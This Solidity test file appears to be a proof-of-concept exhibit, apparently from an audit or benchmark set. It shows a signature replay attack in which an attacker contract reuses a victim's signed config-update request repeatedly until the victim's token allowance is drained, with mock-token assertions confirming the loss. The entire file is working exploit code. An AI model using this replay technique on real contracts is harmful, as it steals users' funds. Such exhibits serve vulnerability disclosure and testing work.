// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintReplay_456_L02_r1 {
    function updateWorkerDeploymentConfigWithSig(
        address tokenAddress,
        bytes32 projectId,
        bytes32 requestID,
        string calldata updatedBase64Config,
        bytes calldata signature
    ) external;
}

interface IERC20Allowance_456_L02_r1 {
    function allowance(address owner, address spender) external view returns (uint256);
}

contract ReplayAttacker_456_L02_r1 {
    function attack(
        address bp,
        address token,
        address victim,
        bytes32 projectId,
        bytes32 requestID,
        string calldata cfg,
        bytes calldata sig,
        uint256 cost
    ) external {
        uint256 n = IERC20Allowance_456_L02_r1(token).allowance(victim, bp) / cost;
        for (uint256 i = 0; i < n; i++) {
            IBlueprintReplay_456_L02_r1(bp).updateWorkerDeploymentConfigWithSig(
                token, projectId, requestID, cfg, sig
            );
        }
    }
}

contract Exploit_456_L02_r1 is ExhibitHarness {
    address private vAddr;
    bytes32 private pId;
    bytes32 private rId;
    string private uCfg;
    bytes private uSig;

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimSetupAndUse() private {
        mockToken.mint(vAddr, 10_000e18);
        vm.prank(vAddr);
        mockToken.approve(address(blueprint), 1_000e18);

        pId = keccak256("replay-project");
        vm.prank(vAddr);
        blueprint.createAgentWithToken(
            pId, "proposal", workerAddress, "server", address(mockToken)
        );
        rId = blueprint.getLatestDeploymentRequestID(vAddr);

        uCfg = "updated-config";
        (uSig, ) = generateSignature(pId, uCfg, "app.crestal.network");
        vm.prank(vAddr);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pId, rId, uCfg, uSig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_admin_action", 1);

        vAddr = vm.addr(0xA11CE);
        _victim(vAddr);
        _protocol(address(blueprint));

        _setupPayments();
        _victimSetupAndUse();

        assertEq(mockToken.balanceOf(vAddr), 9_900e18, "victim first fee");

        ReplayAttacker_456_L02_r1 attacker = new ReplayAttacker_456_L02_r1();
        _attacker(address(attacker));
        attacker.attack(
            address(blueprint),
            address(mockToken),
            vAddr,
            pId,
            rId,
            uCfg,
            uSig,
            100e18
        );

        assertEq(mockToken.balanceOf(vAddr), 9_000e18, "replay did not drain");
    }
}
